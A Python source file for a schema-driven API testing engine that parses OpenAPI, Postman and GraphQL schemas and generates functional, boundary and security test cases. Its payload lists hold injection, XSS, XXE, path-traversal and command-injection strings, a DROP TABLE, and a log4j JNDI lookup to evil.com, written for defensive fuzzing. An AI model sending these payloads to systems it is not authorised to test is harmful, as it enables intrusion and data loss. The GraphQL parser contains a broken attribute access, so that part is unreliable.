"""API Schema-Driven Testing Engine."""

from __future__ import annotations

import hashlib
import json
import random
import re
import string
from dataclasses import dataclass, field
from datetime import UTC, datetime
from enum import Enum
from pathlib import Path
from typing import Any
from urllib.parse import urljoin

import requests


def _now() -> str:
    return datetime.now(UTC).isoformat()


class SchemaType(Enum):
    """API schema types."""
    OPENAPI_3 = "openapi_3"
    SWAGGER_2 = "swagger_2"
    GRAPHQL = "graphql"
    POSTMAN = "postman"
    UNKNOWN = "unknown"


@dataclass
class APIEndpoint:
    """Represents an API endpoint from schema."""
    path: str
    method: str
    operation_id: str | None = None
    summary: str = ""
    description: str = ""
    parameters: list[dict] = field(default_factory=list)
    request_body: dict | None = None
    responses: dict = field(default_factory=dict)
    security: list[dict] = field(default_factory=list)
    tags: list[str] = field(default_factory=list)
    deprecated: bool = False


@dataclass
class SchemaParameter:
    """Parameter definition from schema."""
    name: str
    location: str  # query, path, header, cookie
    required: bool
    schema: dict
    description: str = ""
    example: Any = None


@dataclass
class TestCase:
    """Generated test case for an endpoint."""
    endpoint: APIEndpoint
    name: str
    description: str
    inputs: dict  # parameter_name -> value
    expected_status: int = 200
    validation: dict = field(default_factory=dict)
    category: str = "functional"  # functional, security, negative, boundary


@dataclass
class TestResult:
    """Result of executing a test case."""
    test_case: TestCase
    status_code: int
    response_time_ms: float
    response_body: str
    response_headers: dict
    passed: bool
    errors: list[str] = field(default_factory=list)
    assertions: dict = field(default_factory=dict)


class SchemaParser:
    """Parse API schemas (OpenAPI, GraphQL, etc.)."""

    def __init__(self):
        self.schema: dict = {}
        self.schema_type: SchemaType = SchemaType.UNKNOWN
        self.base_url: str = ""
        self.endpoints: list[APIEndpoint] = []

    def load_file(self, path: str) -> "SchemaParser":
        """Load schema from file."""
        content = Path(path).read_text(encoding="utf-8")
        return self.load_string(content)

    def load_string(self, content: str) -> "SchemaParser":
        """Load schema from string."""
        self.schema = json.loads(content)
        self._detect_type()
        self._parse()
        return self

    def load_url(self, url: str) -> "SchemaParser":
        """Load schema from URL."""
        resp = requests.get(url, timeout=30)
        resp.raise_for_status()
        return self.load_string(resp.text)

    def _detect_type(self):
        """Detect schema type."""
        if "openapi" in self.schema:
            version = self.schema["openapi"]
            if version.startswith("3."):
                self.schema_type = SchemaType.OPENAPI_3
            else:
                self.schema_type = SchemaType.SWAGGER_2
        elif "swagger" in self.schema:
            self.schema_type = SchemaType.SWAGGER_2
        elif "data" in self.schema and "__schema" in self.schema.get("data", {}):
            self.schema_type = SchemaType.GRAPHQL
        elif "info" in self.schema and "item" in self.schema:
            self.schema_type = SchemaType.POSTMAN
        else:
            self.schema_type = SchemaType.UNKNOWN

        # Extract base URL
        if self.schema_type in (SchemaType.OPENAPI_3, SchemaType.SWAGGER_2):
            servers = self.schema.get("servers", [])
            if servers:
                self.base_url = servers[0].get("url", "")
            else:
                host = self.schema.get("host", "")
                base_path = self.schema.get("basePath", "")
                schemes = self.schema.get("schemes", ["https"])
                if host:
                    self.base_url = f"{schemes[0]}://{host}{base_path}"

    def _parse(self):
        """Parse schema into endpoints."""
        if self.schema_type in (SchemaType.OPENAPI_3, SchemaType.SWAGGER_2):
            self._parse_openapi()
        elif self.schema_type == SchemaType.GRAPHQL:
            self._parse_graphql()
        elif self.schema_type == SchemaType.POSTMAN:
            self._parse_postman()

    def _parse_openapi(self):
        """Parse OpenAPI/Swagger schema."""
        paths = self.schema.get("paths", {})
        components = self.schema.get("components", {})

        for path, methods in paths.items():
            for method, op in methods.items():
                if method.upper() not in {"GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"}:
                    continue

                endpoint = APIEndpoint(
                    path=path,
                    method=method.upper(),
                    operation_id=op.get("operationId"),
                    summary=op.get("summary", ""),
                    description=op.get("description", ""),
                    parameters=self._parse_parameters(op.get("parameters", []), components),
                    request_body=self._parse_request_body(op.get("requestBody"), components),
                    responses=op.get("responses", {}),
                    security=op.get("security", []),
                    tags=op.get("tags", []),
                    deprecated=op.get("deprecated", False),
                )
                self.endpoints.append(endpoint)

    def _parse_parameters(self, params: list, components: dict) -> list[SchemaParameter]:
        """Parse parameter definitions."""
        result = []
        for param in params:
            if "$ref" in param:
                ref = param["$ref"]
                param = self._resolve_ref(ref, components)

            schema = param.get("schema", param.get("content", {}))
            result.append(SchemaParameter(
                name=param.get("name", ""),
                location=param.get("in", "query"),
                required=param.get("required", False),
                schema=schema,
                description=param.get("description", ""),
                example=param.get("example"),
            ))
        return result

    def _parse_request_body(self, body: dict | None, components: dict) -> dict | None:
        """Parse request body definition."""
        if not body:
            return None
        if "$ref" in body:
            return self._resolve_ref(body["$ref"], components)
        return body

    def _resolve_ref(self, ref: str, components: dict) -> dict:
        """Resolve JSON reference."""
        parts = ref.split("/")
        if parts[0] == "#" and parts[1] == "components":
            obj = components
            for part in parts[2:]:
                obj = obj.get(part, {})
            return obj
        return {}

    def _parse_graphql(self):
        """Parse GraphQL schema (introspection)."""
        schema_data = self.schema.get("data", {}).__schema or self.schema
        # GraphQL parsing is more complex - would need to parse types, queries, mutations
        # For now, create a generic endpoint for GraphQL
        self.endpoints.append(APIEndpoint(
            path="/graphql",
            method="POST",
            operation_id="graphql",
            summary="GraphQL Endpoint",
            description="GraphQL API endpoint",
            request_body={"content": {"application/json": {"schema": {"type": "object"}}}},
        ))

    def _parse_postman(self):
        """Parse Postman collection."""
        for item in self.schema.get("item", []):
            self._parse_postman_item(item)

    def _parse_postman_item(self, item: dict, path_prefix: str = ""):
        """Parse Postman item recursively."""
        if "request" in item:
            req = item["request"]
            url = req.get("url", {})
            if isinstance(url, str):
                path = url
            else:
                path = url.get("raw", "")
                if "path" in url:
                    path = "/" + "/".join(url["path"])

            method = req.get("method", "GET").upper()
            body = req.get("body", {})
            headers = req.get("header", [])

            endpoint = APIEndpoint(
                path=path,
                method=method,
                operation_id=item.get("name"),
                summary=item.get("name", ""),
                request_body=self._parse_postman_body(body),
                parameters=self._parse_postman_params(url) if isinstance(url, dict) else [],
            )
            self.endpoints.append(endpoint)
        elif "item" in item:
            for subitem in item["item"]:
                self._parse_postman_item(subitem, path_prefix)

    def _parse_postman_body(self, body: dict) -> dict | None:
        """Parse Postman body."""
        if not body:
            return None
        mode = body.get("mode", "")
        if mode == "raw":
            return {"content": {"application/json": {"schema": {"type": "object"}}}}
        elif mode == "formdata":
            return {"content": {"multipart/form-data": {"schema": {"type": "object"}}}}
        elif mode == "urlencoded":
            return {"content": {"application/x-www-form-urlencoded": {"schema": {"type": "object"}}}}
        return None

    def _parse_postman_params(self, url: dict) -> list[SchemaParameter]:
        """Parse Postman URL parameters."""
        params = []
        for qp in url.get("query", []):
            params.append(SchemaParameter(
                name=qp.get("key", ""),
                location="query",
                required=not qp.get("disabled", False),
                schema={"type": "string"},
                description=qp.get("description", ""),
            ))
        return params


class PayloadGenerator:
    """Generate test payloads from schema definitions."""

    def __init__(self):
        self.generators = {
            "string": self._gen_string,
            "integer": self._gen_integer,
            "number": self._gen_number,
            "boolean": self._gen_boolean,
            "array": self._gen_array,
            "object": self._gen_object,
        }

    def generate(self, schema: dict, strategy: str = "valid") -> Any:
        """Generate a value from schema."""
        if "example" in schema:
            return schema["example"]

        if "enum" in schema:
            return random.choice(schema["enum"])

        schema_type = schema.get("type", "string")
        if isinstance(schema_type, list):
            schema_type = schema_type[0]

        if strategy == "invalid":
            return self._gen_invalid(schema, schema_type)

        generator = self.generators.get(schema_type, self._gen_string)
        return generator(schema)

    def _gen_string(self, schema: dict) -> str:
        fmt = schema.get("format", "")
        pattern = schema.get("pattern", "")
        min_len = schema.get("minLength", 0)
        max_len = schema.get("maxLength", 50)

        if fmt == "email":
            return f"test{''.join(random.choices(string.ascii_lowercase, k=5))}@example.com"
        elif fmt == "uuid":
            return "550e8400-e29b-41d4-a716-446655440000"
        elif fmt == "date":
            return "2024-01-15"
        elif fmt == "date-time":
            return "2024-01-15T10:30:00Z"
        elif fmt == "uri":
            return "https://example.com/resource"
        elif fmt == "ipv4":
            return "192.168.1.1"
        elif fmt == "ipv6":
            return "2001:db8::1"
        elif fmt == "password":
            return "TestPass123!"
        elif fmt == "byte":
            return base64.b64encode(b"test").decode()
        elif fmt == "binary":
            return "binary_data"

        if pattern:
            return self._gen_from_pattern(pattern, min_len, max_len)

        length = random.randint(min_len, max_len)
        if "alphanumeric" in pattern.lower() if pattern else False:
            chars = string.ascii_letters + string.digits
        else:
            chars = string.ascii_letters + string.digits + " -_."

        return "".join(random.choices(chars, k=length))

    def _gen_from_pattern(self, pattern: str, min_len: int, max_len: int) -> str:
        """Generate string from regex pattern (simplified)."""
        # Very basic pattern support
        if pattern == "^[a-zA-Z0-9]+$":
            length = random.randint(min_len, max_len)
            return "".join(random.choices(string.ascii_letters + string.digits, k=length))
        elif pattern.startswith("^") and pattern.endswith("$"):
            inner = pattern[1:-1]
            if inner == "[a-z]+":
                length = random.randint(min_len, max_len)
                return "".join(random.choices(string.ascii_lowercase, k=length))
        return "test"

    def _gen_integer(self, schema: dict) -> int:
        minimum = schema.get("minimum", -1000)
        maximum = schema.get("maximum", 1000)
        return random.randint(minimum, maximum)

    def _gen_number(self, schema: dict) -> float:
        minimum = schema.get("minimum", -1000.0)
        maximum = schema.get("maximum", 1000.0)
        return random.uniform(minimum, maximum)

    def _gen_boolean(self, schema: dict) -> bool:
        return random.choice([True, False])

    def _gen_array(self, schema: dict) -> list:
        items_schema = schema.get("items", {"type": "string"})
        min_items = schema.get("minItems", 0)
        max_items = schema.get("maxItems", 5)
        count = random.randint(min_items, max_items)
        return [self.generate(items_schema) for _ in range(count)]

    def _gen_object(self, schema: dict) -> dict:
        properties = schema.get("properties", {})
        required = schema.get("required", [])
        result = {}
        for prop_name, prop_schema in properties.items():
            if prop_name in required or random.random() > 0.3:
                result[prop_name] = self.generate(prop_schema)
        return result

    def _gen_invalid(self, schema: dict, schema_type: str) -> Any:
        """Generate invalid values for negative testing."""
        if schema_type == "string":
            invalid_strings = [
                "",  # empty
                "a" * 10000,  # too long
                "<script>alert(1)</script>",  # XSS
                "' OR 1=1--",  # SQLi
                "../../etc/passwd",  # path traversal
                "${jndi:ldap://evil.com}",  # log4j
                "{{7*7}}",  # SSTI
                "\x00",  # null byte
            ]
            return random.choice(invalid_strings)
        elif schema_type == "integer":
            return "not_a_number"
        elif schema_type == "number":
            return "not_a_number"
        elif schema_type == "boolean":
            return "not_a_boolean"
        elif schema_type == "array":
            return "not_an_array"
        elif schema_type == "object":
            return "not_an_object"
        return None


class TestCaseGenerator:
    """Generate test cases from API endpoints."""

    def __init__(self, parser: SchemaParser, payload_gen: PayloadGenerator):
        self.parser = parser
        self.payload_gen = payload_gen

    def generate_all(self, strategies: list[str] | None = None) -> list[TestCase]:
        """Generate test cases for all endpoints."""
        if strategies is None:
            strategies = ["valid", "invalid", "boundary", "security"]

        test_cases = []
        for endpoint in self.parser.endpoints:
            test_cases.extend(self.generate_for_endpoint(endpoint, strategies))
        return test_cases

    def generate_for_endpoint(self, endpoint: APIEndpoint,
                              strategies: list[str] | None = None) -> list[TestCase]:
        """Generate test cases for a single endpoint."""
        if strategies is None:
            strategies = ["valid", "invalid", "boundary", "security"]

        test_cases = []

        # Parse all parameters
        all_params = {}
        for param in endpoint.parameters:
            all_params[f"{param.location}:{param.name}"] = param

        # Generate test cases for each strategy
        for strategy in strategies:
            if strategy == "valid":
                test_cases.extend(self._gen_valid_cases(endpoint, all_params))
            elif strategy == "invalid":
                test_cases.extend(self._gen_invalid_cases(endpoint, all_params))
            elif strategy == "boundary":
                test_cases.extend(self._gen_boundary_cases(endpoint, all_params))
            elif strategy == "security":
                test_cases.extend(self._gen_security_cases(endpoint, all_params))

        return test_cases

    def _gen_valid_cases(self, endpoint: APIEndpoint, params: dict) -> list[TestCase]:
        """Generate valid test cases."""
        cases = []

        # Happy path
        inputs = {}
        for key, param in params.items():
            if param.required:
                inputs[param.name] = self.payload_gen.generate(param.schema, "valid")
            elif random.random() > 0.5:
                inputs[param.name] = self.payload_gen.generate(param.schema, "valid")

        # Request body
        if endpoint.request_body:
            body_schema = endpoint.request_body.get("content", {}).get("application/json", {}).get("schema", {})
            if body_schema:
                inputs["body"] = self.payload_gen.generate(body_schema, "valid")

        cases.append(TestCase(
            endpoint=endpoint,
            name=f"{endpoint.method} {endpoint.path} - valid",
            description="Valid request with all required parameters",
            inputs=inputs,
            expected_status=200,
            category="functional",
        ))

        # Optional parameters only
        if any(not p.required for p in params.values()):
            inputs = {}
            for key, param in params.items():
                if not param.required and random.random() > 0.3:
                    inputs[param.name] = self.payload_gen.generate(param.schema, "valid")
            if inputs:
                cases.append(TestCase(
                    endpoint=endpoint,
                    name=f"{endpoint.method} {endpoint.path} - optional_only",
                    description="Request with only optional parameters",
                    inputs=inputs,
                    expected_status=200,
                    category="functional",
                ))

        return cases

    def _gen_invalid_cases(self, endpoint: APIEndpoint, params: dict) -> list[TestCase]:
        """Generate invalid test cases."""
        cases = []

        # Missing required parameters
        for key, param in params.items():
            if param.required:
                inputs = {}
                for k, p in params.items():
                    if k != key and p.required:
                        inputs[p.name] = self.payload_gen.generate(p.schema, "valid")
                if endpoint.request_body:
                    body_schema = endpoint.request_body.get("content", {}).get("application/json", {}).get("schema", {})
                    if body_schema:
                        inputs["body"] = self.payload_gen.generate(body_schema, "valid")

                cases.append(TestCase(
                    endpoint=endpoint,
                    name=f"{endpoint.method} {endpoint.path} - missing_{param.name}",
                    description=f"Missing required parameter: {param.name}",
                    inputs=inputs,
                    expected_status=400,
                    category="negative",
                ))

        # Invalid parameter types
        for key, param in params.items():
            inputs = {}
            for k, p in params.items():
                if k == key:
                    inputs[p.name] = self.payload_gen.generate(p.schema, "invalid")
                elif p.required:
                    inputs[p.name] = self.payload_gen.generate(p.schema, "valid")

            cases.append(TestCase(
                endpoint=endpoint,
                name=f"{endpoint.method} {endpoint.path} - invalid_{param.name}",
                description=f"Invalid type for parameter: {param.name}",
                inputs=inputs,
                expected_status=400,
                category="negative",
            ))

        # Invalid body
        if endpoint.request_body:
            body_schema = endpoint.request_body.get("content", {}).get("application/json", {}).get("schema", {})
            if body_schema:
                cases.append(TestCase(
                    endpoint=endpoint,
                    name=f"{endpoint.method} {endpoint.path} - invalid_body",
                    description="Invalid request body",
                    inputs={"body": self.payload_gen.generate(body_schema, "invalid")},
                    expected_status=400,
                    category="negative",
                ))

        return cases

    def _gen_boundary_cases(self, endpoint: APIEndpoint, params: dict) -> list[TestCase]:
        """Generate boundary test cases."""
        cases = []

        for key, param in params.items():
            schema = param.schema
            schema_type = schema.get("type", "string")

            if schema_type in ("integer", "number"):
                # Min/max boundaries
                for bound in ["minimum", "maximum"]:
                    if bound in schema:
                        inputs = {}
                        for k, p in params.items():
                            if p.required:
                                inputs[p.name] = self.payload_gen.generate(p.schema, "valid")
                        inputs[param.name] = schema[bound]
                        cases.append(TestCase(
                            endpoint=endpoint,
                            name=f"{endpoint.method} {endpoint.path} - boundary_{param.name}_{bound}",
                            description=f"Boundary value for {param.name}: {bound}={schema[bound]}",
                            inputs=inputs,
                            expected_status=200,
                            category="boundary",
                        ))

                        # Off by one
                        val = schema[bound]
                        if isinstance(val, (int, float)):
                            inputs[param.name] = val + (1 if bound == "minimum" else -1)
                            cases.append(TestCase(
                                endpoint=endpoint,
                                name=f"{endpoint.method} {endpoint.path} - boundary_{param.name}_{bound}_off_by_one",
                                description=f"Off-by-one for {param.name}: {bound}",
                                inputs=inputs,
                                expected_status=400,
                                category="boundary",
                            ))

            elif schema_type == "string":
                for bound in ["minLength", "maxLength"]:
                    if bound in schema:
                        inputs = {}
                        for k, p in params.items():
                            if p.required:
                                inputs[p.name] = self.payload_gen.generate(p.schema, "valid")
                        length = schema[bound]
                        if bound == "minLength":
                            inputs[param.name] = "a" * max(0, length - 1)
                        else:
                            inputs[param.name] = "a" * (length + 1)
                        cases.append(TestCase(
                            endpoint=endpoint,
                            name=f"{endpoint.method} {endpoint.path} - boundary_{param.name}_{bound}",
                            description=f"String length boundary for {param.name}: {bound}={length}",
                            inputs=inputs,
                            expected_status=400 if bound == "maxLength" else 200,
                            category="boundary",
                        ))

        return cases

    def _gen_security_cases(self, endpoint: APIEndpoint, params: dict) -> list[TestCase]:
        """Generate security-focused test cases."""
        cases = []

        payloads = {
            "sql_injection": ["' OR 1=1--", "'; DROP TABLE users--", "1' OR '1'='1"],
            "xss": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)"],
            "command_injection": ["; ls", "| cat /etc/passwd", "`id`", "$(id)"],
            "path_traversal": ["../../etc/passwd", "..\\..\\windows\\system32", "%2e%2e%2f%2e%2e%2f"],
            "xxe": ['<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'],
            "ssti": ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>"],
            "ldap_injection": ["*)(uid=*))(|(uid=*"],
            "xpath_injection": ["' or '1'='1", "'] | //user['1'='1"],
            "nosql_injection": ["{$ne: null}", "{$gt: ''}", "{$where: '1==1'}"],
        }

        for key, param in params.items():
            if param.location in ("query", "form", "body"):
                for category, pl_list in payloads.items():
                    for payload in pl_list[:2]:  # Limit per category
                        inputs = {}
                        for k, p in params.items():
                            if p.required and k != key:
                                inputs[p.name] = self.payload_gen.generate(p.schema, "valid")
                        inputs[param.name] = payload

                        cases.append(TestCase(
                            endpoint=endpoint,
                            name=f"{endpoint.method} {endpoint.path} - {category}_{param.name}",
                            description=f"{category} payload in {param.name}",
                            inputs=inputs,
                            expected_status=400,
                            category="security",
                        ))

        return cases


class APITestRunner:
    """Execute API test cases."""

    def __init__(self, base_url: str, auth: dict | None = None,
                 default_headers: dict | None = None, timeout: int = 30):
        self.base_url = base_url.rstrip("/")
        self.auth = auth
        self.default_headers = default_headers or {}
        self.timeout = timeout
        self.session = requests.Session()

    def run(self, test_case: TestCase) -> TestResult:
        """Run a single test case."""
        url = urljoin(self.base_url + "/", test_case.endpoint.path.lstrip("/"))
        method = test_case.endpoint.method

        # Prepare request
        headers = self.default_headers.copy()
        params = {}
        data = None
        json_data = None

        for key, value in test_case.inputs.items():
            if key == "body":
                json_data = value
            else:
                params[key] = value

        start = time.time()
        try:
            resp = self.session.request(
                method, url,
                params=params if params else None,
                data=data,
                json=json_data,
                headers=headers,
                auth=self.auth,
                timeout=self.timeout,
            )
            elapsed = (time.time() - start) * 1000

            result = TestResult(
                test_case=test_case,
                status_code=resp.status_code,
                response_time_ms=elapsed,
                response_body=resp.text,
                response_headers=dict(resp.headers),
                passed=self._validate(test_case, resp),
                assertions={},
            )

            # Run assertions
            result.assertions = self._run_assertions(test_case, resp, result)

            return result

        except requests.exceptions.Timeout:
            return TestResult(
                test_case=test_case,
                status_code=0,
                response_time_ms=self.timeout * 1000,
                response_body="",
                response_headers={},
                passed=False,
                errors=["Request timeout"],
            )
        except Exception as e:
            return TestResult(
                test_case=test_case,
                status_code=0,
                response_time_ms=(time.time() - start) * 1000,
                response_body="",
                response_headers={},
                passed=False,
                errors=[str(e)],
            )

    def run_batch(self, test_cases: list[TestCase],
                  delay: float = 0.1) -> list[TestResult]:
        """Run multiple test cases."""
        results = []
        for tc in test_cases:
            results.append(self.run(tc))
            if delay > 0:
                time.sleep(delay)
        return results

    def _validate(self, test_case: TestCase, resp: requests.Response) -> bool:
        """Validate response against expected."""
        # Check status code
        if test_case.expected_status and resp.status_code != test_case.expected_status:
            return False

        # Check response schema if defined
        expected_responses = test_case.endpoint.responses
        if str(resp.status_code) in expected_responses:
            # Could validate against schema here
            pass

        return True

    def _run_assertions(self, test_case: TestCase, resp: requests.Response,
                        result: TestResult) -> dict:
        """Run custom assertions."""
        assertions = {}

        # Status code assertion
        assertions["status_code"] = {
            "expected": test_case.expected_status,
            "actual": resp.status_code,
            "passed": resp.status_code == test_case.expected_status,
        }

        # Response time assertion
        assertions["response_time"] = {
            "max_ms": test_case.validation.get("max_response_time_ms", 5000),
            "actual_ms": result.response_time_ms,
            "passed": result.response_time_ms <= test_case.validation.get("max_response_time_ms", 5000),
        }

        # Content type assertion
        content_type = resp.headers.get("Content-Type", "")
        expected_type = test_case.validation.get("content_type", "application/json")
        assertions["content_type"] = {
            "expected": expected_type,
            "actual": content_type,
            "passed": expected_type in content_type,
        }

        # JSON schema validation (if response is JSON and schema available)
        if "application/json" in content_type:
            try:
                json_data = resp.json()
                assertions["valid_json"] = {"passed": True}
            except json.JSONDecodeError:
                assertions["valid_json"] = {"passed": False, "error": "Invalid JSON"}

        return assertions


class APISchemaTester:
    """High-level API schema-driven testing."""

    def __init__(self, base_url: str, schema_path: str | None = None,
                 auth: dict | None = None, headers: dict | None = None):
        self.base_url = base_url
        self.parser = SchemaParser()
        self.payload_gen = PayloadGenerator()
        self.test_gen = TestCaseGenerator(self.parser, self.payload_gen)
        self.runner = APITestRunner(base_url, auth, headers)

        if schema_path:
            self.load_schema(schema_path)

    def load_schema(self, path: str):
        """Load API schema."""
        if path.startswith("http://") or path.startswith("https://"):
            self.parser.load_url(path)
        else:
            self.parser.load_file(path)

    def load_schema_string(self, content: str):
        """Load API schema from string."""
        self.parser.load_string(content)

    def generate_tests(self, strategies: list[str] | None = None) -> list[TestCase]:
        """Generate all test cases."""
        return self.test_gen.generate_all(strategies)

    def run_tests(self, test_cases: list[TestCase] | None = None,
                  strategies: list[str] | None = None,
                  delay: float = 0.1) -> list[TestResult]:
        """Run tests."""
        if test_cases is None:
            test_cases = self.generate_tests(strategies)
        return self.runner.run_batch(test_cases, delay)

    def get_summary(self, results: list[TestResult]) -> dict:
        """Get test summary."""
        passed = sum(1 for r in results if r.passed)
        failed = len(results) - passed
        by_category: dict[str, dict] = {}

        for r in results:
            cat = r.test_case.category
            if cat not in by_category:
                by_category[cat] = {"passed": 0, "failed": 0, "total": 0}
            by_category[cat]["total"] += 1
            if r.passed:
                by_category[cat]["passed"] += 1
            else:
                by_category[cat]["failed"] += 1

        return {
            "total": len(results),
            "passed": passed,
            "failed": failed,
            "pass_rate": passed / len(results) if results else 0,
            "by_category": by_category,
            "avg_response_time_ms": sum(r.response_time_ms for r in results) / len(results) if results else 0,
        }


import base64
import time